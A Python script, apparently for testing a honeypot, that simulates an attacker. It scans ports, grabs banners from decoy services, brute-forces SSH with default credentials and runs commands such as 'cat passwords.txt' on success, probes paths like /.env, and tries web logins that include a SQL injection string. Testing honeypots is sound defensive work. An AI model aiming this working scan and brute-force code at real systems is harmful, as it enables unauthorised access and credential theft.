#!/usr/bin/env python3

import sys
import socket
import datetime
import urllib.request
import urllib.parse

import paramiko

SSH_PORT = 2222
WEB_PORT = 8080
SCAN_PORTS = [21, 22, 23, 25, 80, 443, 2222, 3306, 5900, 8080]
DECOY_PORTS = [21, 23, 25, 3306, 5900]

SSH_GUESSES = [("root", "toor"), ("admin", "admin"), ("root", "123456"), ("pi", "raspberry")]
WEB_GUESSES = [("admin", "admin"), ("admin", "password"), ("root", "letmein"), ("' OR '1'='1", "x")]
WEB_PATHS = ["/", "/admin", "/phpmyadmin", "/.env"]
SSH_COMMANDS = ["whoami", "id", "ls", "cat passwords.txt", "uname -a"]

LOG_FILE = "attacker_log.txt"


def log(message):
    now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{now}] {message}"
    print(line)
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")


def port_scan(target):
    log("--- Step 1: port scan ---")
    for port in SCAN_PORTS:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(1)
        result = s.connect_ex((target, port))
        s.close()
        log(f"port {port}: {'OPEN' if result == 0 else 'closed'}")


def poke_decoys(target):
    log("--- Step 2: connecting to decoy ports ---")
    for port in DECOY_PORTS:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((target, port))
            banner = s.recv(1024)
            log(f"port {port} banner: {banner!r}")
            s.send(b"HELLO\r\n")
            s.close()
        except Exception as e:
            log(f"port {port} failed: {e}")


def ssh_attack(target):
    log("--- Step 3: SSH password guessing ---")
    for user, password in SSH_GUESSES:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(target, port=SSH_PORT, username=user, password=password,
                           timeout=5, allow_agent=False, look_for_keys=False)
            log(f"SSH login worked: {user}/{password}")
            for cmd in SSH_COMMANDS:
                stdin, stdout, stderr = client.exec_command(cmd)
                output = stdout.read().decode(errors="replace").strip()
                log(f"  ran '{cmd}' -> {output}")
            client.close()
            return  # stop after the first success, like a real attacker would
        except Exception as e:
            log(f"SSH login failed {user}/{password}: {e}")


def web_attack(target):
    log("--- Step 4: website probing and login guessing ---")
    base = f"http://{target}:{WEB_PORT}"
    for path in WEB_PATHS:
        try:
            response = urllib.request.urlopen(base + path, timeout=5)
            log(f"GET {path} -> HTTP {response.status}")
        except Exception as e:
            log(f"GET {path} failed: {e}")

    for user, password in WEB_GUESSES:
        data = urllib.parse.urlencode({"username": user, "password": password}).encode()
        try:
            response = urllib.request.urlopen(base + "/login", data=data, timeout=5)
            log(f"POST login {user}/{password} -> HTTP {response.status}")
        except Exception as e:
            log(f"POST login {user}/{password} failed: {e}")


def main():
    if len(sys.argv) != 2:
        print("Usage: python3 attacker_sim.py <honeypot_ip>")
        sys.exit(1)
    target = sys.argv[1]
    log(f"=== Simulated attack on {target} started ===")
    port_scan(target)
    poke_decoys(target)
    ssh_attack(target)
    web_attack(target)
    log("=== Simulated attack finished ===")


if __name__ == "__main__":
    main()
